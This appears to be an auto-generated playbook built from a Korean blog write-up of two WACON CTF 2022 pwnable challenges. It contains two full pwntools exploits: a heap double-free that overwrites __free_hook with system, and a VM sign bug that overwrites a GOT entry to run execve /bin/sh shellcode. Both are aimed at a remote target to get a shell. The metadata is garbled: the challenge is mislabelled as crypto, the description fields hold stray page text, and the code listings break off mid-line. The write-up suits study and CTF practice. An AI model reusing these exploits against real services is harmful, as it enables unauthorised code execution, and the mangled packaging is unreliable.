# WACON CTF 2022 본선 Pwnable Write up + 후기

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F05EF1C7881CBEBB`
> Repository: url/blog-sechack-kr-aaa5a1aed4
> Original path: https://blog.sechack.kr/82
> Source: https://blog.sechack.kr/82
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Sechack 2022. 7. 18. 03:48 System - START 반응형 System - END 와콘 본선장인데 웅장했다. 장소는 매우 마음에 들었다.

## Concept

Sechack 2022. 7. 18. 03:48 System - START 반응형 System - END 와콘 본선장인데 웅장했다. 장소는 매우 마음에 들었다.

## Objective

Reproduce the documented solution for WACON CTF 2022 본선 Pwnable Write up + 후기 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- old style
- (]V\AV\ - pwn

## Tools

netcat, python, pwntools, file

## Phases

### analysis: **old style**

오랜만에 보는 힙 문제이다. 1년 전까지만 해도 빡세게 힙 꼬아서 익스해야되는 문제들 많이 보였는데 이제는 힙익스 자체가 old style이 된것같다. 아무튼 취약점은 간단하다. free하고 포인터 초기화 안해줘서 double free bug가 터진다. Dockerfile을 보면 ubuntu19.04이다. tcache에 추가된 key검증때문에 double free bug가 안되지만 어디까지나 그건 tcache한정이다. tcache꽉채우고 fastbin에서 double free bug하면 된다. tcache가 비어있을때 fastbin이나 smallbin에서 chunk를 할당하면 glibc는 tcache를 우선적으로 사용하려고 한다는 특징때문에 뒤에 있는 chunk들이 tcache로 들어가게 되는데 이러한 특징 때문에 fastbin에서 double free를 일으켜도 tcache bin으로 들어가서 size맞춰줄 필요 없이 편하게 익스할 수 있다. 자세한건 tcache bin stash

```python
from pwn import *

r = remote("{target_ip}", 12345)
#r = process("./attackme")
libc = ELF("./libc.so.6")

def create(data):
    r.sendlineafter("[3] Show entry\n", "1")
    r.sendafter("Enter entry\n", data)

def delete(idx):
    r.sendlineafter("[3] Show entry\n", "2")
    r.sendlineafter("index\n", str(idx))

def show(idx):
    r.sendlineafter("[3] Show entry\n", "3")
    r.sendlineafter("index\n", str(idx))

create(p64(0)+p64(0x531)+p64(0)*2)

for i in range(0x15):
    create("Sechack")

delete(1)
delete(2)
show(2)

heap_leak = u64(r.recv(6).ljust(8, b"\x00"))
unsorted_chunk = heap_leak - 0x30
print(hex(heap_leak))

for i in range(6):
    delete(i+3)

delete(9)
delete(8)

for i in range(7):
    create("Sechack")

create(p64(unsorted_chunk))
create("Sechack")
create("Sechack")
create("Sechack")

for i in range(1, 8):
    delete(i)

delete(8)
delete(9)
delete(8)

delete(0x20)
show(0x20)

libc_leak = u64(r.recvuntil("\x7f").ljust(8, b"\x00"))
libc_base = libc_leak - libc.sym["__malloc_hook"] - 0x70
system = libc_base + libc.sym["system"]
free_hook = libc_base + libc.sym["__free_hook"]
#malloc_hook = libc_leak - 0x70
print(hex(libc_base))

for i in range(7):
    create("Sechack")

create(p64(free_hook))
create("Sechack")
create(b"/bin/sh\x00")
create(p64(system))

delete(0x1f)

r.interactive()
```

**Expected:** void __fastcall __noreturn main(__int64 a1, char **a2, char **a3)
{
  int i; // [rsp+14h] [rbp-19Ch]
  int v4; // [rsp+18h] [rbp-198h]
  unsigned int v5; // [rsp+1Ch] [rbp-194h]
  unsigned int v6; // [rsp+1Ch] [rbp-194h]
  __int64 s[50]; // [rsp+20h] [rbp-190h] BYREF

  s[49] = __readfsqword(0x28u);
  sub_95A(a1, a2, a3);
  memset(s, 0, 0x180uLL);
  while ( 1 )
  {
    while ( 1 )
    {
      v4 = sub_9D1();
      if ( v4 != 1 )
        break;
      for ( i = 0; ; ++i )
      {
        if ( i > 47 )
          goto LABEL_8;
        if ( !s[i] )
          break;
      }
      s[i] = (__int64)malloc(0x30uLL);
      puts("Enter entry");
      read(0, (void *)s[i], 0x30uLL);
      puts("Created entry.");
LABEL_8:
      if ( i == 48 )
        puts("All entries are full");
    }
    if ( v4 == 2 )
    {
      puts("Enter entry index");
      v5 = sub_A5A();
      if ( v5 > 0x2F || !s[v5] )
        goto LABEL_13;
      free((void *)s[v5]);
      puts("Deleted entry.");
    }
    else if ( v4 =
...
FROM ubuntu:19.04

RUN sed -i 's@archive.ubuntu.com@old-releases.ubuntu.com@g' /etc/apt/sources.list
RUN sed -i 's@security.ubuntu.com@old-releases.ubuntu.com@g' /etc/apt/sources.list

RUN apt-ge

### analysis: **(]V\AV\ - pwn**

이 문제는 웹만 계속 보다가 대회 끝나기 5시간 전에 분석하기 시작해서 시간부족으로 못풀고 집와서 마저 익스 짠 문제이다. 조금만 더 일찍 잡았으면 대회중에 풀 수 있었는데 아쉽다. main함수에서는 파일을 읽거나 파일이 없을경우 직접 입력을 받는다. 입력받을 메모리를 mmap으로 할당하는데 여기에는 rwx권한이 있다. 즉 Shellcode를 넣어서 실행시킬 수 있다는 말이다. 그리고 어떤 주소에 계속 1씩 더해가면서(디버깅 결과 0으로 초기화 되어있음) 그 값을 인덱스로 삼아서 mmap으로 할당받은 메모리에서 우리가 입력한 값을 가져와서 sub_1340함수에 인자로 전달한다. 이 함수가 메인 루틴인데 opcode를 받고 opcode에 따라서 정해진 동작을 수행하는 전형적인 vm문제이다. 문제 설명에 이렇게 적혀있는데 진짜로 비트 연산이 구현되어 있다. 취약점은 여기서 터지는데 v12는 선언부 보면 알겠지만 자료형이 char이고 v2도 char형으로 형변환해서 넣어준다. 즉 음수로

```python
from pwn import *

#r = process(["./vm", "-"])
r = remote("{target_ip}", 9000)

#\x91\x00\x08 > 8

shellcode = b"\x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x56\x53\x54\x5f\x6a\x3b\x58\x31\xd2\x0f\x05"

payload = b"\x24\xe8\xff\x24\xe9\xff\x24\xea\xff\x24\x00\xff\x24\x01\xff\x24\x02\xff\x24\x03\xff" #make exit got 0xffffffffffff and buf 0xffffffffffffff
payload += b"\x24\x01\xfd\x24\xe9\x01\x24\x02\xfe\x24\xea\x02" #exit got overwrite rwx top 4bytes
payload += b"\x91\x00\x08\x24\x03\x00\x24\xe8\x03\xd3" #exit got overwrite 0xff00 lower 2bytes and call exit
payload += b"\x90"*(0x10000-len(payload+shellcode))
payload += shellcode

r.send(payload)

r.interactive()
```

**Expected:** __int64 __fastcall main(int a1, char **a2, char **a3)
{
  char *v3; // rdi
  char **v4; // rbx
  FILE *v5; // rax
  int v6; // eax
  int v7; // edi
  char v8; // al
  unsigned int v9; // ebp

  if ( a1 == 2 )
  {
    v3 = a2[1];
    if ( *(_WORD *)v3 == 45 )
      goto LABEL_5;
    v4 = a2 + 1;
    v5 = fopen(v3, "rb");
    if ( v5 )
    {
      if ( *(_WORD *)*v4 != 45 )
      {
LABEL_6:
        sub_11F0(v5);
        setbuf(stdin, 0LL);
        setbuf(stdout, 0LL);
        sub_1250();
        while ( 1 )
        {
          v7 = *((unsigned __int16 *)&qword_4090 + 0x7E);
          *((_WORD *)&qword_4090 + 126) = v7 + 1;
          v8 = getopcode(v7);
          sub_1340(v8);
        }
      }
LABEL_5:
      v6 = dup(0);
      v5 = fdopen(v6, "rb");
      goto LABEL_6;
    }
    v9 = 2;
    dprintf(2, "cannot open %s\n", *v4);
  }
  else
  {
    v9 = 1;
    dprintf(2, "Usage: %s \n", *a2);
  }
  return v9;
}
...
char __fastcall sub_1340(char a1)
{
  int v1; // edi
  __int16 v2; // ax
  int v3; // edi
  int v4; // edi
  unsigned __int8 v5; // bl
  int v6; // edi
  int v7; // edi
  int v8; // edi
  __int16 v9; // bp
  int v10; // edi
  int v11; // edi
  char v12; // bl

## Source

- Repository: `url/blog-sechack-kr-aaa5a1aed4`
- Path: `https://blog.sechack.kr/82`
- Commit: ``
- URL: https://blog.sechack.kr/82

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
